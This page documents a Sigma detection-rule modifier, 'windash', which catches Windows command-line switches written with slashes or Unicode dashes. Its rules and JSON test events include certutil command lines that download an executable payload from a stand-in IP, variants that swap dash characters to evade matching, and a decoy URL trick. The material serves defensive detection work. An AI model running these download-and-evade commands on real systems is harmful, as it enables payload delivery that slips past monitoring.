---
icon: hunt
title: Windash switches
description: Match Windows switches written with a slash or a Unicode dash as well as a hyphen.
badges: ["windash", "filters"]
attack: ["T1027.010"]
---

> [!TIP] Do this
> 1. Write every Windows switch with a hyphen and add `windash`: `CommandLine|windash|contains: '-urlcache'`.
> 2. Exclude known deployment tools by parent and path in a [filter file](/docs/pipelines/filters).

## Switches with many spellings

Windows hands each program its command line as one string and leaves the parsing to the program, so every tool decides for itself what a switch looks like. Many built-in tools accept `-`, `/` and several Unicode dashes interchangeably, and [Wietze Beukema's research](https://wietze.github.io/blog/windows-command-line-obfuscation) found a long list of binaries that do. For a rule writer that means one switch can be spelled five ways, and the `windash` modifier expands a value into all of them.

| Character | Code point | Example |
| --- | --- | --- |
| Hyphen-minus | U+002D | `certutil -urlcache` |
| Slash | U+002F | `certutil /urlcache` |
| En dash | U+2013 | `certutil –urlcache` |
| Em dash | U+2014 | `certutil —urlcache` |
| Horizontal bar | U+2015 | `certutil ―urlcache` |

The rule below is a simplified [Suspicious Download Via Certutil.EXE](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_certutil_download.yml) for [T1105](https://attack.mitre.org/techniques/T1105/), written with a hyphen the way most people would type it. Four of the test events are the same download with a different switch character each time.

```sigma live targets="splunk,esql,kusto@microsoft_xdr" focus="10-13"
title: Certutil downloads a file
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    - Image|endswith: '\certutil.exe'
    - OriginalFileName: 'CertUtil.exe'
  selection_cli:
    CommandLine|contains:
      - '-urlcache'
      - '-verifyctl'
  selection_url:
    CommandLine|contains: 'http'
  condition: all of selection_*
level: high
```
```json events
[
  {"_expect": true, "_note": "An attacker uses certutil with hyphen switches to download a payload", "Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil.exe -urlcache -split -f http://203.0.113.7/p.exe C:\\Users\\Public\\p.exe"},
  {"_expect": true, "_note": "An attacker uses certutil with slash switches to download a payload", "Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil.exe /urlcache /split /f http://203.0.113.7/p.exe C:\\Users\\Public\\p.exe"},
  {"_expect": true, "_note": "An attacker swaps certutil hyphens for en dash characters to dodge matching", "Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil.exe –urlcache –split –f http://203.0.113.7/p.exe C:\\Users\\Public\\p.exe"},
  {"_expect": true, "_note": "An attacker prefixes certutil switches with horizontal bar characters to dodge matching", "Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil.exe ―verifyctl ―f http://203.0.113.7/p.exe"},
  {"_expect": false, "_note": "A user dumps a downloaded root certificate with certutil", "Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil.exe -dump C:\\Users\\alice\\Downloads\\root.cer"}
]
```

Only the hyphen version and the harmless dump come out right. Before reading on, try to fix the rule with a single modifier on `CommandLine` in `selection_cli`.

## The `windash` fix

`CommandLine|windash|contains` writes each value once per switch character, so the two values in the rule become ten patterns in the converted query. That catches the attacks, and it also flags a deployment agent that runs `certutil -urlcache` against an internal server. It would be tempting to exclude the internal host name, but the last test event is an attacker who appends that name to their own command, so the exclusion keys on the parent process in a filter file instead.

```sigma live targets="splunk,esql,kusto@microsoft_xdr" focus="10-13"
title: Certutil downloads a file
id: 4b8f2d71-5c3e-4a6b-9e0d-7f1a2b3c4d5e
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    - Image|endswith: '\certutil.exe'
    - OriginalFileName: 'CertUtil.exe'
  selection_cli:
    CommandLine|windash|contains:
      - '-urlcache'
      - '-verifyctl'
  selection_url:
    CommandLine|contains: 'http'
  condition: all of selection_*
level: high
```
```json events
[
  {"_expect": true, "_note": "An attacker uses certutil with hyphen switches to download a payload", "Image": "C:\\Windows\\System32\\certutil.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "certutil.exe -urlcache -split -f http://203.0.113.7/p.exe C:\\Users\\Public\\p.exe"},
  {"_expect": true, "_note": "An attacker uses certutil with slash switches to download a payload", "Image": "C:\\Windows\\System32\\certutil.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "certutil.exe /urlcache /split /f http://203.0.113.7/p.exe C:\\Users\\Public\\p.exe"},
  {"_expect": true, "_note": "An attacker swaps certutil hyphens for en dash characters to dodge matching", "Image": "C:\\Windows\\System32\\certutil.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "certutil.exe –urlcache –split –f http://203.0.113.7/p.exe C:\\Users\\Public\\p.exe"},
  {"_expect": true, "_note": "An attacker prefixes certutil switches with horizontal bar characters to dodge matching", "Image": "C:\\Windows\\System32\\certutil.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "certutil.exe ―verifyctl ―f http://203.0.113.7/p.exe"},
  {"_expect": false, "_note": "A user dumps a downloaded root certificate with certutil", "Image": "C:\\Windows\\System32\\certutil.exe", "ParentImage": "C:\\Windows\\explorer.exe", "CommandLine": "certutil.exe -dump C:\\Users\\alice\\Downloads\\root.cer"},
  {"_expect": false, "_note": "The Contoso deploy agent downloads its update package with certutil from an internal host", "Image": "C:\\Windows\\System32\\certutil.exe", "ParentImage": "C:\\Program Files\\Contoso\\Deploy\\deploy-agent.exe", "CommandLine": "certutil.exe -urlcache -f http://deploy.contoso.com/pkg/agent-update.msi C:\\ProgramData\\Contoso\\agent-update.msi"},
  {"_expect": true, "_note": "An attacker appends the internal deploy host to a malicious URL as a decoy", "Image": "C:\\Windows\\System32\\certutil.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "certutil.exe /urlcache /f http://203.0.113.7/p.exe?deploy.contoso.com C:\\Users\\Public\\p.exe"}
]
```
```yaml filter focus="6-10"
title: Contoso deployment agent downloads
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 4b8f2d71-5c3e-4a6b-9e0d-7f1a2b3c4d5e # Certutil downloads a file
  selection:
    ParentImage: 'C:\Program Files\Contoso\Deploy\deploy-agent.exe'
  condition: not selection
```

All seven events pass. The filter compares the full parent path, because writing to `C:\Program Files` needs administrator rights, while dropping a `deploy-agent.exe` in a download folder costs nothing. My advice is to use `windash` on every Windows switch you write, even for tools you believe accept only one form, because the extra patterns are cheap and you rarely know every parser. SigmaHQ does the same across its `certutil` rules.

## References

- [Sigma modifiers](https://sigmahq.io/docs/basics/modifiers.html)
- [Sigma specification: Modifiers](https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-appendix-modifiers.md)
- [SigmaHQ: Filters](https://sigmahq.io/docs/meta/filters.html)
- [Wietze Beukema: Windows command-line obfuscation](https://wietze.github.io/blog/windows-command-line-obfuscation)
- [windows-command-line-obfuscation on GitHub](https://github.com/wietze/windows-command-line-obfuscation)
- [SigmaHQ: Suspicious Download Via Certutil.EXE](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_certutil_download.yml)
- [ATT&CK T1027.010: Command Obfuscation](https://attack.mitre.org/techniques/T1027/010/)
- [ATT&CK T1105: Ingress Tool Transfer](https://attack.mitre.org/techniques/T1105/)
